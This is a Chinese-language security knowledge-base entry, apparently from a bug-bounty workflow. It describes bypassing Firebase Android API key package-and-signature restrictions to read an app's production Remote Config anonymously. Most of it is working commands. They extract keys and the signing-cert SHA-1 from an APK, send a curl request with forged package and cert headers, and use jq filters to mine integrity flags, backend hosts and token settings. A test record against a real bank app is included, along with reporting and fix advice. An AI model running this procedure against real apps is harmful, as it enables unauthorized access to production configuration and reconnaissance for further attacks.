# Firebase Remote Config：API key 绑定了「包名+签名」也能匿名拉全量配置

> 姊妹条目：`kb:firebase-remote-config-rest-unauth-fetch-apk-apikey`（无限制 key 的通用取法）、
> `kb:firebase-dev-project-remoteconfig-hosting-unauth-sdk-license`（多环境 / dev 项目挖掘）。
> **本条纠正了前者的一个结论**：前者把「403 + key 被限制为包名/签名」列为「一般放弃」，
> 实测证明该限制**可绕过**——因为限制所依赖的包名与签名证书本身就随 APK 公开分发。

## 0. 一句话
Firebase 对 Android key 的 `API_KEY_ANDROID_APP_BLOCKED` 只校验请求头里的
`X-Android-Package` 与 `X-Android-Cert`（签名证书 SHA-1），而这两项都能从公开 APK 静态提取。
补齐这两个头后，`firebase:fetch` 依然对一个未登录、未安装 App 的任意客户端返回**生产 Remote Config 全量**。

## 1. 前置条件
- 目标有公开发布的 Android 包（APKPure / 官网 / 应用商店镜像）。
- APK 里能取到：API key（`AIza[0-9A-Za-z_-]{35}`）、appId（`1:<num>:android:<hash>`）、PROJECT_ID、签名证书 SHA-1。
- 项目**未强制 App Check**（若已强制，缺 App Check token 仍会 401/403，本方法无效）。
- 无需账号、无需安装、无需真实 `app_instance_id`。**只读**，不要调 PATCH / updateMask。

## 2. 提取四要素（全部静态，来自 APK）

```bash
APK=app.apk
mkdir -p apk_x && unzip -o "$APK" 'resources.arsc' 'classes*.dex' 'META-INF/*' -d apk_x/

# 2.1 API key（多把都抠出来，逐一试）
strings -a apk_x/resources.arsc apk_x/classes*.dex \
  | grep -Eo 'AIza[0-9A-Za-z_-]{35}' | sort -u

# 2.2 appId + PROJECT_ID
strings -a apk_x/resources.arsc apk_x/classes*.dex \
  | grep -Ei 'google_app_id|[0-9]+:android:[0-9a-f]+|projects/[a-z0-9-]+' | sort -u
# appId 形如 1:<PROJECT_NUMBER>:android:<HASH>
# PROJECT_ID 形如 <brand>prod / <brand>-android-xxxxx，必须取准确值，不能用包名猜

# 2.3 签名证书 SHA-1（关键一步）
openssl pkcs7 -inform DER -in apk_x/META-INF/BNDLTOOL.RSA -print_certs -noout 2>/dev/null \
  | openssl x509 -fingerprint -sha1 -noout
# 或（v2/v3 签名、无 *.RSA 时）：
apksigner verify --print-certs "$APK" | grep -i 'SHA-1 digest'
# 输出形如 SHA1 Fingerprint=E9:A2:83:...:43 → 去掉冒号转小写即为 X-Android-Cert 的值
```

要点：
- `X-Android-Cert` 的值是**证书 DER 的 SHA-1，小写无冒号**，不是 base64、不是 MD5。
- 包名不是从 `AndroidManifest.xml` 猜，用 `aapt2 dump badging "$APK" | grep package:` 取 `package=` 与 `versionName`/`versionCode`，
  与 body 的 `package_name` / `app_version` / `app_build` 保持完全一致。
- 多把 key × 多套 (package, cert) 组合试；企业内部可能有 dev/prod 两个签名。

## 3. 发请求（核心）

```bash
PROJECT_ID='<PROJECT_ID>'
API_KEY='<FIREBASE_API_KEY>'
APP_ID='1:<PROJECT_NUMBER>:android:<HASH>'
PKG='<applicationId>'
CERT='<sha1-lowercase-no-colons>'

curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/${PROJECT_ID}/namespaces/firebase:fetch" \
  -H "X-Goog-Api-Key: ${API_KEY}" \
  -H "X-Android-Package: ${PKG}" \
  -H "X-Android-Cert: ${CERT}" \
  -H 'Content-Type: application/json' \
  -d "{
        \"app_instance_id\":\"$(uuidgen | tr 'A-Z' 'a-z')\",
        \"app_id\":\"${APP_ID}\",
        \"language_code\":\"<locale>\",
        \"platform_version\":\"33\",
        \"time_zone\":\"<target-tz>\",
        \"app_version\":\"<versionName>\",
        \"app_build\":\"<versionCode>\",
        \"package_name\":\"${PKG}\"
      }" \
  -o rc.json -w 'HTTP %{http_code}  %{size_download} bytes\n'
```

- `app_instance_id` 任意 UUIDv4 即可。
- `app_version` / `app_build` / `package_name` 用 APK 真实值，避免按版本分桶导致条目缺失。
- 本机有代理一定加 `--noproxy '*'`，否则代理页可能伪造 200/403。

## 4. 判据与三态对照（缺一不可）

```bash
jq '.state, .templateVersion, (.entries|length)' rc.json
jq -r '.entries[].key' rc.json | sort | head -50
```

| 请求 | 期望 | 含义 |
|---|---|---|
| key + package + cert（全齐） | **200**，`entries` 非空、`state`/`templateVersion` 有值 | 成立：绑定被绕过，配置匿名可读 |
| 同 key、去掉 `X-Android-Cert` | 403 `API_KEY_ANDROID_APP_BLOCKED` | 证明 200 由「包名+签名」校验决定，不是泛洪 |
| 同 body、换 dex 内无关 key | 403 `API_KEY_SERVICE_BLOCKED` | 排除「任意 key 都返回 200」 |
| 同 key、换一个不匹配 appId | 403 | 证明 appId 与项目真绑定 |

错误码速查：
- `API_KEY_ANDROID_APP_BLOCKED` → cert/package 之一不对（最常见：SHA1 用了 MD5、带冒号、用了 debug 签名）。
- `API_KEY_SERVICE_BLOCKED` → 这把 key 不是该项目的 Firebase key（APK 里常混 Maps/第三方 SDK key）。
- `PERMISSION_DENIED` / 401 要求 App Check token → 项目已强制 App Check，本路径到此为止。
- 400 `INVALID_ARGUMENT` → body 缺 `app_id` 或格式错。
- 200 但 `entries: []` → 条件分发未命中，改 `app_version`/`platform_version`/`language_code` 再试。

## 5. 返回体里挖什么
```bash
jq -r '.entries[] | select(.key|test("integrity|attest|root|jailbreak|tamper";"i")) | .key+" = "+.value' rc.json
jq -r '.entries[] | select(.key|test("url|base|endpoint|host";"i")) | .key+" = "+.value' rc.json
jq -r '.entries[] | select(.key|test("timeout|session|token|expire";"i")) | .key+" = "+.value' rc.json
jq -r '.entries[] | select(.key|test("on_off|enable|feature|version|force";"i")) | .key+" = "+.value' rc.json
```
高价值项：
- **完整性/防篡改开关**：`PLAY_INTEGRITY_ENABLED=false`、`ATTEST_SIGNING_ENABLED=false`、`ROOT_DETECTION_*` —— 直接告诉你设备完整性校验没启用，是后续动态分析/改包/中间人测试的前置情报。
- **会话与令牌策略**：`SESSION_TOKEN_TIMEOUT` 等，影响重放与并发测试节奏。
- **功能开关与灰度**：未上线业务、区域限定入口。
- **后端基址**：移动端各业务线 API 拓扑，直接接攻击面枚举。
- 运营文案 key：未发布活动与业务规划。

## 6. 定性与上报要点
- **这不是"key 泄露"**：Firebase API key 随 APK 公开分发，单独上报会被判误报。
  成立点在于**生产配置内容可被任意匿名客户端读取**，且该 key 的「包名+签名限制」被公开材料绕过，不构成访问控制。
- 报告必须带三态对照（200 / 去掉 cert 的 403 / 无关 key 的 403），否则容易被驳回为"泛洪命中"。
- 做**数据面阴性对照**再定级：`firebaseio.com/<proj>/.json`（404=无 RTDB）、
  `storage.googleapis.com/storage/v1/b/<proj>.appspot.com/o`（401=桶未匿名）、
  `datastore .../runQuery`（401=需 OAuth）。三条都在 → 只能写"配置层泄露"。
- 修复方向：启用 App Check 强制校验；Remote Config 内不放敏感开关值；
  不要把「校验开关」本身放在客户端可读的配置里（等于把防线状态告诉对手）。

## 7. 去标识化实测记录
- 目标：某拉美银行 Android App（Flutter/原生混合，versionCode 21xxxxxxx）的**生产** Firebase 项目。
- 来源：公开 APKPure 包；四要素均由 `resources.arsc` + `META-INF/BNDLTOOL.RSA` 静态提取。
- 请求：上述 curl（随机 UUID、真实 package/version，带 `X-Android-Package` + `X-Android-Cert`）。
- 回显：`HTTP 200`，59488 字节，`state=UPDATE`，`templateVersion=1447`，`entries` 共 **139** 条；
  含 `ATTEST_SIGNING_ENABLED=false`、`PLAY_INTEGRITY_ENABLED=false`、`SESSION_TOKEN_TIMEOUT=15`
  及全部功能开关与运营文案。
- 对照：移除 `X-Android-Cert` → `403 API_KEY_ANDROID_APP_BLOCKED`（"Requests from this Android
  client application <pkg> are blocked"）；换 dex 内另一把 key → `403 API_KEY_SERVICE_BLOCKED`。
- 结论：绑定式 key 仍可匿名全量拉取生产配置；severity medium（只读配置层，未触达业务数据）。